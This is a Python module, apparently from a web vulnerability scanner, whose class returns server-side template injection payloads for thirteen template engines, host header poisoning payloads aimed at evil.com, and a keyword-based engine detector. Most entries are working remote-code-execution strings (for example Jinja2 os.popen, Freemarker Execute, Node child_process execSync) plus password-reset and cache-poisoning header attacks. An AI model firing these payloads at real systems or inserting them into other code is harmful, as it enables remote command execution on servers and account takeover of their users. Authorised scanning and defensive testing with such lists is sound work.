import re
from typing import Dict, List, Any


class SSTIHostHeaderExploits:
    """Advanced SSTI (all template engines) and Host Header attack exploits."""

    def generate_ssti_payloads(self) -> List[Dict]:
        return [
            # Jinja2 (Python/Flask)
            {'name': 'Jinja2 SSTI', 'payload': '{{7*77777}}', 'expect': '54444329', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'jinja2'},
            {'name': 'Jinja2 RCE', 'payload': '{{lipsum.__globals__["os"].popen("id").read()}}', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'jinja2'},
            {'name': 'Jinja2 config dump', 'payload': '{{config.items()}}', 'severity': 'HIGH', 'type': 'ssti', 'engine': 'jinja2'},

            # Twig (PHP/Symfony)
            {'name': 'Twig SSTI', 'payload': '{{7*77777}}', 'expect': '54444329', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'twig'},
            {'name': 'Twig RCE', 'payload': "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}", 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'twig'},

            # Freemarker (Java)
            {'name': 'Freemarker SSTI', 'payload': '${7*77777}', 'expect': '54444329', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'freemarker'},
            {'name': 'Freemarker RCE', 'payload': '<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'freemarker'},

            # Velocity (Java)
            {'name': 'Velocity SSTI', 'payload': '#set($x=7*77777)$x', 'expect': '54444329', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'velocity'},
            {'name': 'Velocity RCE', 'payload': "#set($s='')#set($chr=$s.getClass().forName('java.lang.Runtime'))#set($runtime=$chr.getRuntime())$runtime.exec('id')", 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'velocity'},

            # ERB (Ruby)
            {'name': 'ERB SSTI', 'payload': '<%= 7*77777 %>', 'expect': '54444329', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'erb'},
            {'name': 'ERB RCE', 'payload': '<%= system("id") %>', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'erb'},

            # Pug (Node.js)
            {'name': 'Pug SSTI', 'payload': '#{7*77777}', 'expect': '54444329', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'pug'},
            {'name': 'Pug RCE', 'payload': '#{global.process.mainModule.require("child_process").execSync("id")}', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'pug'},

            # Smarty (PHP)
            {'name': 'Smarty SSTI', 'payload': '{7*77777}', 'expect': '54444329', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'smarty'},
            {'name': 'Smarty RCE', 'payload': '{php}echo `id`;{/php}', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'smarty'},

            # Blade (Laravel)
            {'name': 'Blade SSTI', 'payload': '{{7*77777}}', 'expect': '54444329', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'blade'},
            {'name': 'Blade RCE', 'payload': '{{phpinfo()}}', 'severity': 'HIGH', 'type': 'ssti', 'engine': 'blade'},

            # EJS (Node.js)
            {'name': 'EJS SSTI', 'payload': '<%= 7*77777 %>', 'expect': '54444329', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'ejs'},
            {'name': 'EJS RCE', 'payload': '<%= global.process.mainModule.require("child_process").execSync("id") %>', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'ejs'},

            # Handlebars (Node.js)
            {'name': 'Handlebars SSTI', 'payload': '{{7*77777}}', 'expect': '54444329', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'handlebars'},
            {'name': 'Handlebars RCE', 'payload': '{{#with "s" as |s|}}{{#with s.constructor as |c|}}{{#with c.constructor as |f|}}{{f "return global.process.mainModule.require(\'child_process\').execSync(\'id\')" }}{{/with}}{{/with}}{{/with}}', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'handlebars'},

            # Mako (Python)
            {'name': 'Mako SSTI', 'payload': '${7*77777}', 'expect': '54444329', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'mako'},
            {'name': 'Mako RCE', 'payload': '<%import os%><%x=os.popen("id").read()%>${x}', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'mako'},

            # Thymeleaf (Java/Spring)
            {'name': 'Thymeleaf SSTI', 'payload': '__${7*77777}__', 'expect': '54444329', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'thymeleaf'},
            {'name': 'Thymeleaf RCE', 'payload': '__${T(java.lang.Runtime).getRuntime().exec("id")}__', 'severity': 'CRITICAL', 'type': 'ssti', 'engine': 'thymeleaf'},
        ]

    def generate_host_header_payloads(self) -> List[Dict]:
        return [
            {'name': 'Host header poisoning', 'headers': {'Host': 'evil.com'}, 'severity': 'HIGH', 'type': 'host_header'},
            {'name': 'X-Forwarded-Host', 'headers': {'X-Forwarded-Host': 'evil.com'}, 'severity': 'HIGH', 'type': 'host_header'},
            {'name': 'Double Host header', 'headers': {'Host': 'target.com, evil.com'}, 'severity': 'HIGH', 'type': 'host_header'},
            {'name': 'Host with port', 'headers': {'Host': 'target.com:8080'}, 'severity': 'MEDIUM', 'type': 'host_header'},
            {'name': 'Password reset poisoning', 'description': 'Set Host: evil.com during password reset flow', 'severity': 'CRITICAL', 'type': 'host_header'},
            {'name': 'Web cache poisoning via Host', 'description': 'Poison cache with Host: evil.com', 'severity': 'HIGH', 'type': 'host_header'},
            {'name': 'Routing-based SSRF', 'headers': {'Host': 'internal-service.local'}, 'severity': 'HIGH', 'type': 'host_header'},
        ]

    def detect_ssti_engine(self, body: str) -> List[Dict]:
        findings = []
        indicators = {
            'jinja2': ['jinja', 'flask', 'werkzeug'],
            'twig': ['twig', 'symfony'],
            'freemarker': ['freemarker', 'ftl'],
            'velocity': ['velocity', 'vm'],
            'erb': ['erb', 'ruby', 'rails'],
            'smarty': ['smarty', 'tpl'],
            'blade': ['blade', 'laravel'],
            'ejs': ['ejs', 'express'],
            'handlebars': ['handlebars', 'hbs'],
            'mako': ['mako', 'pylons'],
            'thymeleaf': ['thymeleaf', 'spring'],
        }
        body_lower = body.lower()[:5000]
        for engine, keywords in indicators.items():
            if any(kw in body_lower for kw in keywords):
                findings.append({'type': 'template_engine', 'severity': 'LOW', 'detail': f'{engine.title()} template engine detected', 'confidence': 0.6})
        return findings
